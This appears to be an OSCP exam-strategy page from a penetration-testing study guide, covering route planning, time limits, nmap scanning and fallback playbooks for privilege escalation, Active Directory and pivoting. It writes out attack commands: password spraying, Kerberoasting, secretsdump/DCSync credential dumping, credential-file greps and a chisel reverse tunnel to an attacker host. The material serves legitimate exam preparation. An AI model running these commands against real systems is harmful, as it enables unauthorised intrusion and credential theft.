> **Purpose:** the exam is won by route planning and time discipline, not by knowing one more exploit. Decide which boxes you are going to own before you scan, put a hard clock on every rabbit hole, and when a machine stalls, run a fixed cascade instead of re-running the same command. This page is the decision layer above the technique pages: the score arithmetic, the 45-minute rule, the zero-miss scan, and one stuck playbook each for foothold, Linux, Windows, AD and pivoting.

## Plan the route

### Step 01 — Do the score arithmetic before the first scan

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```text
Three standalones   20 each (10 user + 10 root/SYSTEM) = 60
Active Directory    40 for the set
Passing mark        70 (confirm against the current official guide)

Route A   2 standalones (40) + AD set (40) = 80
Route B   3 standalones (60) + partial AD (10+) = 70+
```

```bash
cat > <OUTPUT_FILE> <<'EOF'
Route:      A — two standalones + the AD set
Target 1:   10.10.10.11   drop if no foothold by 03:00
Target 2:   10.10.10.12
AD start:   after 40 standalone points, or at the 8-hour mark
Hard stops: no single box past 90 minutes without a new lead
EOF
cat <OUTPUT_FILE>
```

**Look for:** a written route with named targets and the order you will attack them, plus the box you are willing to drop. The pass mark is high enough that a balanced route beats one perfect box.
**Decision:** the score adds to 70 or more with a route you can actually finish → start. It does not → add the third standalone to the plan, or move the AD set earlier.
**Next:** Step 02 before the first scan.
**Common mistake:** attacking in the order the control panel lists the machines. Attack in the order that maximises points per hour, and leave the hardest box for last.
**Evidence:** the route file with a timestamp — it is the first note in the report's timeline.

### Step 02 — Put a hard clock on every box

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
date +%H:%M
echo "<TARGET_IP> start $(date +%H:%M) cutoff $(date -d '+45 min' +%H:%M)" >> ~/exam/clock.txt
cat ~/exam/clock.txt
```

```text
Minute  0-10   port sweep and service versions
Minute 10-25   deepest probe of the most promising port
Minute 25-40   secondary ports and a second wordlist
Minute 40-45   synthesis: is there a new lead?
Minute 45      no new lead -> document, revert, switch box
```

**Look for:** the cutoff time written down next to the target, and a new fact — a credential, a path, a version match — in the last 15 minutes.
**Decision:** a new lead appeared → extend by one 15-minute block and reset the clock. No lead at the cutoff → revert the host, record the dead ends, and switch. Never exceed 90 minutes on one machine.
**Next:** Step 03 on the next machine, or the matching stuck playbook (Steps 04-08) if you stay.
**Common mistake:** "I am almost there" at minute 50. Sunk cost is the most expensive thing in the exam; the other boxes are still worth points.
**Evidence:** the clock file, the revert log, and one line on what you tried — it explains the time in the report.

## Work the box

### Step 03 — Run the two-stage zero-miss scan

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
ports=$(nmap -p- --min-rate 1000 -T4 -Pn <TARGET_IP> | grep -E '^[0-9]+/' | cut -d/ -f1 | tr '\n' ',' | sed 's/,$//')
echo "$ports"
nmap -sC -sV -p"$ports" -Pn <TARGET_IP> -oN <OUTPUT_FILE>
sudo nmap -sU --top-ports 20 -Pn <TARGET_IP> -oN udp-scan.txt &
```

**Look for:** every open TCP port, a version and default scripts on each, and the occasional UDP-only service (SNMP, DNS, TFTP). The staged scan finishes in about two minutes; `-A -p-` in one shot takes far longer and can drop packets.
**Decision:** versions on every port → start with the highest-value service (web, SMB, then the rest). A high port the first sweep missed → re-scan before you declare the box empty.
**Next:** Step 04 if the likely service yields nothing.
**Common mistake:** scanning only the top 1,000 ports, or running `-A -p-` as the first command and burning the first 20 minutes. A high exam port is a deliberate test.
**Evidence:** both scan files, saved by host, with the command line at the top.

### Step 04 — Foothold stuck: re-scan, re-bust, default creds, searchsploit

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
nmap -p- --min-rate 5000 -Pn <TARGET_IP>
curl -s "http://<TARGET_IP>/robots.txt"
ffuf -u "http://<TARGET_IP>/FUZZ" -w <WORDLIST> -mc all -fc 404
searchsploit <PRODUCT> <VERSION>
```

```bash
# default credentials before brute force, on every login you have seen
hydra -l admin -p admin <TARGET_IP> http-get /
nxc smb <TARGET_IP> -u 'administrator' -p '<PASSWORD>' --shares
```

**Look for:** a port the first sweep missed, a path the first wordlist missed (`/backup`, `/old`, `/test`, `/dev`), a version with a public exploit, or a login that accepts a default pair.
**Decision:** any of those appears → pursue it with the matching service page. Nothing after a full re-sweep and a second wordlist → the box is a privesc or credential-reuse problem; get a shell by another route or drop it at the cutoff.
**Next:** Step 03 to re-scan another host, or the relevant service page once you have a vector.
**Common mistake:** brute-forcing a login before trying three default pairs and reading the page source for comments and endpoints.
**Evidence:** the second scan, the second wordlist, and the exploit or credential that worked.

## Unstick the escalation

### Step 05 — Linux privesc stuck: the five-check cascade

**Priority:** Core · **Run on:** Target · **Status:** Documented

```bash
sudo -l
find / -perm -4000 -type f 2>/dev/null
getcap -r / 2>/dev/null
cat /etc/crontab
grep -r "password" /var/www/ 2>/dev/null
cat ~/.bash_history
```

**Look for:** a `NOPASSWD` entry you can drive with GTFOBins, an unusual SUID binary, a capability such as `cap_setuid`, a root cron job with a writable target, or a password in a config or history file.
**Decision:** any hit → exploit it with the Linux privesc page. All five clean → run LinPEAS once and chase only red/yellow findings; do not run a kernel exploit until the exact version matches.
**Next:** the Linux privesc page for the specific check, then Step 08 if the box is owned.
**Common mistake:** starting with LinPEAS. It prints hundreds of lines and buries the one finding the five manual checks would have shown in two minutes.
**Evidence:** the command that proved the escalation, plus the proof file read from its original path.

### Step 06 — Windows privesc stuck: privileges, creds, services, RunAs

**Priority:** Core · **Run on:** Target · **Status:** Documented

```powershell
whoami /priv
systeminfo
cmdkey /list
wmic service get name,displayname,pathname,startmode
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer
Get-History
```

**Look for:** `SeImpersonate` or `SeAssignPrimaryToken` (Potato family), an unquoted service path or weak service permissions, `AlwaysInstallElevated` set twice, stored credentials for `runas`, or a missing patch that matches the build.
**Decision:** a privilege is abusable → Potato or the matching technique. Stored credentials → `runas /user:` once. Nothing → WinPEAS once, then a version-matched kernel exploit only as a last resort.
**Next:** the Windows privesc page for the specific vector, then Step 08.
**Common mistake:** ignoring `cmdkey /list` and PowerShell history. Reused admin credentials resolve more exam boxes than kernel exploits.
**Evidence:** the privilege or credential used, the command, and the proof file as Administrator/SYSTEM.

### Step 07 — AD stuck: users, one spray, roast, graph, then DCSync

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
kerbrute userenum --dc <DOMAIN_CONTROLLER_IP> -d <DOMAIN> <USERLIST>
rpcclient -U "" <DOMAIN_CONTROLLER_IP> -c enumdomusers
nxc smb <DOMAIN_CONTROLLER_IP> -u <USERLIST> -p '<PASSWORD>' --continue-on-success
impacket-GetNPUsers <DOMAIN>/ -dc-ip <DOMAIN_CONTROLLER_IP> -usersfile <USERLIST> -no-pass
impacket-GetUserSPNs <DOMAIN>/<USERNAME>:<PASSWORD> -dc-ip <DOMAIN_CONTROLLER_IP> -request
bloodhound-python -u <USERNAME> -p '<PASSWORD>' -d <DOMAIN> -ns <DOMAIN_CONTROLLER_IP> -c all
impacket-secretsdump <DOMAIN>/<USERNAME>:<PASSWORD>@<DOMAIN_CONTROLLER_IP>
```

**Look for:** a valid username list, one password that works somewhere, an AS-REP or Kerberoast hash that cracks, a BloodHound edge you can actually use, or — once you are Domain Admin — the DCSync dump.
**Decision:** a roastable account → crack offline and reuse. Graph shows a short ACL path → follow it. Nothing → re-enumerate every host with the credentials you already have; AD is a credential snowball, not a brute-force target.
**Next:** the AD pages for the specific edge, then Step 08.
**Common mistake:** spraying a large password list. One seasonal password across all users avoids lockout; a wide spray locks the domain and loses the set.
**Evidence:** the username source, the hash and its crack, the graph path, and the DCSync output (redacted per the engagement rules).

### Step 08 — Pivot stuck, then the abandonment rule

**Priority:** Core · **Run on:** Kali and target · **Status:** Documented

```bash
ping -c2 <ATTACKER_IP>
which ssh socat chisel
ssh -D <SOCKS_PORT> -N <USERNAME>@<TARGET_IP>
proxychains nmap -sT -p 80,445,3389 <INTERNAL_SUBNET>
```

```bash
# when SOCKS is too slow for a full sweep
chisel server -p <LOCAL_PORT> --reverse
# on the target
./chisel client <ATTACKER_IP>:<LOCAL_PORT> R:socks
```

**Look for:** the compromised host reaching Kali, an SSH client or chisel binary on it, and a proxychained scan that returns answers from the internal subnet.
**Decision:** the tunnel answers → scan the hidden subnet and return to Step 04 for each new host. No egress of any kind → try a different pivot host or protocol; if 45 minutes pass with no route, drop the chain and bank the flags you already have.
**Next:** Step 03 on the first internal host answers, or the report if the chain is abandoned.
**Common mistake:** pivoting before you own the host properly. A shell you cannot re-obtain is not a pivot; stabilise and record the path first.
**Evidence:** the egress test, the tunnel command, the scanning output, and the reason the chain was abandoned if it was.

## Decision tree

| Finding | Do this | Do not |
| --- | --- | --- |
| No route written down | Score the exam first (Step 01) | Start scanning the first IP |
| 45 minutes, no new lead | Revert and switch (Step 02) | "One more try" |
| Port sweep looks thin | Re-scan all TCP + UDP (Step 03) | Assume the box is empty |
| Version on a port | `searchsploit` in 30 seconds (Step 04) | Read the whole exploit first |
| Shell but no root | Five-check cascade (Step 05/06) | Run LinPEAS/WinPEAS first |
| AD user but no path | Roast + BloodHound (Step 07) | Spray a large wordlist |
| One host, no route deeper | Try a second pivot, then drop (Step 08) | Rebuild the same tunnel five times |

## Troubleshooting

| Symptom | Cause | Fix |
| --- | --- | --- |
| Re-running the same command | Rabbit hole | Apply Step 02 and switch boxes |
| "Almost there" past the cutoff | Sunk cost | Revert and bank other points |
| Accounts lock during a spray | Too many attempts | One password, check the lockout policy first |
| Proxychained scans hang | Connect scan through SOCKS is slow | `-sT`, small port list, then chisel |
| Flags captured but not submitted | Deferred admin | Paste into the control panel immediately |
| Report needs a command you did not save | Notes skipped | Recover from shell history and document the gap |

## Evidence

- The route plan and the clock log, with timestamps.
- Both scan files per host, and the UDP scan.
- The revert log and a one-line record of every dead end.
- The credential or exploit that unstuck each stage.
- Every flag captured in the control panel, with the screenshot filename in the notes.

## References

- `nmap -h`, `ffuf -h`, `searchsploit -h`, `ssh -h`, `chisel --help`.
- OffSec exam guide: <https://help.offsec.com/hc/en-us/articles/360040165632-OSCP-Exam-Guide>
- OffSec FAQ (scoring and tool rules): <https://help.offsec.com/hc/en-us>
- GTFOBins: <https://gtfobins.github.io/>
- BloodHound: <https://bloodhound.readthedocs.io/>

## Related pages

- Exam Execution & Reporting — workspace, proof capture and the report.
- OSCP Exam Checklist — the tick-list and the hour-by-hour checkpoints.
- Troubleshooting — when the network, not the box, is the problem.
- OSCP Attack Workflow — the per-box sequence this page puts a clock on.

## Verification note

Commands were adapted from the private lotus-vault exam battlecards and standalone-engine notes, then checked against the locally installed `nmap`, `ffuf`, `searchsploit`, `ssh`, `proxychains`, `nxc`, `impacket-*` and `bloodhound-python` help output where the tool exists. The `chisel` client, `kerbrute`, `LinPEAS`, `WinPEAS`, `cmdkey` and `runas` are not installed here and are named as standard tools from source.

No exam was taken for this page, so every step is **Documented**. Scoring, the pass mark, tool restrictions and timings are set by OffSec and have changed before — confirm them against the current official guide before exam day. The 45-minute and 90-minute limits are a working rule for pacing, not an official requirement.
